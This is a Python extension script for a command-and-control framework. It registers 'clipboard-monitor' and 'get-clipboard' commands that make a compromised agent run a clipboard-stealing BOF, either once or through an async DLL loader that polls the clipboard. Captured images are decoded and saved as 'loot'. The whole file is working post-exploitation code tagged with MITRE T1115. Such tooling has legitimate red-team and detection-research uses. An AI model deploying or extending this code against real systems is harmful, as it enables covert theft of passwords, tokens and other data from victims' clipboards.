import conquest
import os.path 
import base64, time

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"
SCRIPT_DIR = os.path.dirname(__file__)
    
# Only register async command if the DLL exists
if os.path.exists(ASYNC_DLL):
    cmd_clipboardMonitor = (
        conquest.createCommand(name="clipboard-monitor", description="Monitor and output clipboard changes to the agent console (async).", example="clipboard-monitor --interval 2", 
                            message="Tasked agent to monitor for clipboard changes.", mitre=["T1115"])
                .addFlagInt("--interval", "interval", "Polling interval in seconds (default: 5).", False, 5)
                .setHandler(lambda agentId, cmdline, args: (
                    interval := conquest.get_int(args, 0),

                    bof := os.path.join(SCRIPT_DIR, "clipboard-monitor.x64.o"),
                    params := conquest.bof_pack("ii", [
                        1,           # i: Monitor/Async mode
                        interval,    # i: Polling interval in seconds
                    ]),

                    conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}") if os.path.exists(bof)
                    else conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)
                ))
    ).registerToGroup("situational awareness")

# ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~ #

def _getClipboardOutput(agentId, output):
      conquest.output(agentId, output)

      prefix = "[+] Encoded Image: "
      if prefix not in output:
          return
      raw = output[output.index(prefix) + len(prefix):].strip()

      try:
          filename = f"clipboard_{int(time.time())}.bmp"
          conquest.add_screenshot(agentId, filename, base64.b64decode(raw), "Added via clipboard-monitor BOF.")
          conquest.success(agentId, f"Clipboard image stored in loot: {filename}")
      
      except Exception as e:
          conquest.error(agentId, f"Failed to store clipboard image: {e}", "")

cmd_getClipboard = (
    conquest.createCommand(name="get-clipboard", description="Retrieve clipboard contents.", example="get-clipboard", 
                        message="Tasked agent to retrieve clipboard contents.", mitre=["T1115"])
            .setHandler(lambda agentId, cmdline, args: (
                bof := os.path.join(SCRIPT_DIR, "clipboard-monitor.x64.o"),
                params := conquest.bof_pack("ii", [
                    0,     # i: One-time request/Sync mode
                    0,     # i: Polling interval, not used in sync mode
                ]),

                conquest.execute_alias(agentId, cmdline, f"bof {bof} {params}") if os.path.exists(bof)
                else conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)
            ))
            .setOutputHandler(_getClipboardOutput) 
    ).registerToGroup("situational awareness")